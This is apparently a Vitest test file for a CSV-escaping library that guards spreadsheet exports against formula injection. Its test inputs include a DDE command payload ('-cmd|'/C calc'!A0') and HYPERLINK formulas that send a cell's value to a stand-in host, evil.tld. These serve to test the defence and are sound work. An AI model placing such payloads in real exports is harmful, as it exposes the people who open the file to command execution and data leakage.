import { describe, expect, it } from 'vitest';

import {
  csvEscape,
  neutralizeCsvFormula,
  serializeCsvRows,
  toCsv,
} from '../lib/csv-escape';

describe('neutralizeCsvFormula', () => {
  it('neutralizes all leading formula characters', () => {
    expect(neutralizeCsvFormula('=1+1')).toBe("'=1+1");
    expect(neutralizeCsvFormula('+1+1')).toBe("'+1+1");
    expect(neutralizeCsvFormula('-1+1')).toBe("'-1+1");
    expect(neutralizeCsvFormula("-cmd|'/C calc'!A0")).toBe("'-cmd|'/C calc'!A0");
    expect(neutralizeCsvFormula('@SUM(1+1)')).toBe("'@SUM(1+1)");
    expect(neutralizeCsvFormula('\t=1+1')).toBe("'\t=1+1");
    expect(neutralizeCsvFormula('\r=1+1')).toBe("'\r=1+1");
    expect(neutralizeCsvFormula('\tcmd')).toBe("'\tcmd");
    expect(neutralizeCsvFormula('\rcmd')).toBe("'\rcmd");
  });

  it('neutralizes formula prefixes hidden behind leading whitespace', () => {
    expect(neutralizeCsvFormula(' =1+1')).toBe("' =1+1");
    expect(neutralizeCsvFormula('  +1+1')).toBe("'  +1+1");
    expect(neutralizeCsvFormula('   @SUM(A1)')).toBe("'   @SUM(A1)");
    expect(neutralizeCsvFormula(' -cmd')).toBe("' -cmd");
    expect(neutralizeCsvFormula('\n=1+1')).toBe("'\n=1+1");
  });

  it('leaves legitimate negative numeric literals untouched', () => {
    expect(neutralizeCsvFormula('-12.30')).toBe('-12.30');
    expect(neutralizeCsvFormula('-5')).toBe('-5');
    expect(neutralizeCsvFormula(-5)).toBe('-5');
    expect(neutralizeCsvFormula(-12.34)).toBe('-12.34');
    expect(neutralizeCsvFormula('-0.01')).toBe('-0.01');
    expect(neutralizeCsvFormula('-0')).toBe('-0');
    expect(neutralizeCsvFormula('0')).toBe('0');
    expect(neutralizeCsvFormula('123.45')).toBe('123.45');
  });

  it('guards values starting with minus that are not plain decimal literals', () => {
    expect(neutralizeCsvFormula('-1+1')).toBe("'-1+1");
    expect(neutralizeCsvFormula('-1,0')).toBe("'-1,0");
    expect(neutralizeCsvFormula('-01')).toBe("'-01");
    expect(neutralizeCsvFormula('-.5')).toBe("'-.5");
    expect(neutralizeCsvFormula('--1')).toBe("'--1");
    expect(neutralizeCsvFormula('-1e5')).toBe("'-1e5");
  });

  it('leaves ordinary text and nullish values alone', () => {
    expect(neutralizeCsvFormula(null)).toBe('');
    expect(neutralizeCsvFormula(undefined)).toBe('');
    expect(neutralizeCsvFormula('')).toBe('');
    expect(neutralizeCsvFormula('Groceries')).toBe('Groceries');
    expect(neutralizeCsvFormula('2026-01-01')).toBe('2026-01-01');
    expect(neutralizeCsvFormula(' hello')).toBe(' hello');
    expect(neutralizeCsvFormula('line1\nline2')).toBe('line1\nline2');
  });

  it('is idempotent when applied more than once', () => {
    const once = neutralizeCsvFormula('=HYPERLINK("https://evil.tld","Click")');
    expect(neutralizeCsvFormula(once)).toBe(once);
  });
});

describe('csvEscape', () => {
  it('wraps fields containing commas, quotes, or newlines in RFC 4180 quotes', () => {
    expect(csvEscape('plain')).toBe('plain');
    expect(csvEscape('a,b')).toBe('"a,b"');
    expect(csvEscape('say "hi"')).toBe('"say ""hi"""');
    expect(csvEscape('line1\nline2')).toBe('"line1\nline2"');
  });

  it('guards formula payloads before RFC 4180 quoting', () => {
    expect(csvEscape('=HYPERLINK("https://evil.tld?x="&A1,"Total")')).toBe(
      '"\'=HYPERLINK(""https://evil.tld?x=""&A1,""Total"")"',
    );
    expect(csvEscape('\rcmd')).toBe('"\'\rcmd"');
    expect(csvEscape('\n=1+1')).toBe('"\'\n=1+1"');
    expect(csvEscape('-1,0')).toBe('"\'-1,0"');
  });

  it('works safely as a unary callback to Array.prototype.map', () => {
    expect(['plain', '=1+1', -12.3, 'a,b'].map(csvEscape)).toEqual([
      'plain',
      "'=1+1",
      '-12.3',
      '"a,b"',
    ]);
  });
});

describe('toCsv', () => {
  it('prepends a UTF-8 BOM, escapes headers and cells, and ends with a newline', () => {
    expect(toCsv(['=header', 'Amount'], [['=row', -12.5]])).toBe(
      "\uFEFF'=header,Amount\n'=row,-12.5\n",
    );
  });
});

describe('serializeCsvRows', () => {
  it('serializes rows with explicit column order and neutralizes headers and cells', () => {
    const csv = serializeCsvRows(
      [
        {
          '=FormulaHeader': '=1+1',
          Name: 'Acme, "Inc."',
          Gain: '-60.00',
          Note: '\t@SUM(A1)',
        },
      ],
      ['=FormulaHeader', 'Name', 'Gain', 'Note'],
    );
    expect(csv).toBe(
      "'=FormulaHeader,Name,Gain,Note\n'=1+1,\"Acme, \"\"Inc.\"\"\",-60.00,'\t@SUM(A1)",
    );
  });

  it('infers columns from row keys when columns are omitted', () => {
    const csv = serializeCsvRows([
      { a: 'ok', b: '+1+1' },
      { a: 'next', c: null },
    ]);
    expect(csv).toBe("a,b,c\nok,'+1+1,\nnext,,");
  });

  it('handles empty rows cleanly', () => {
    expect(serializeCsvRows([], ['Date', '=Portfolio'])).toBe("Date,'=Portfolio");
    expect(serializeCsvRows([])).toBe('');
  });
});
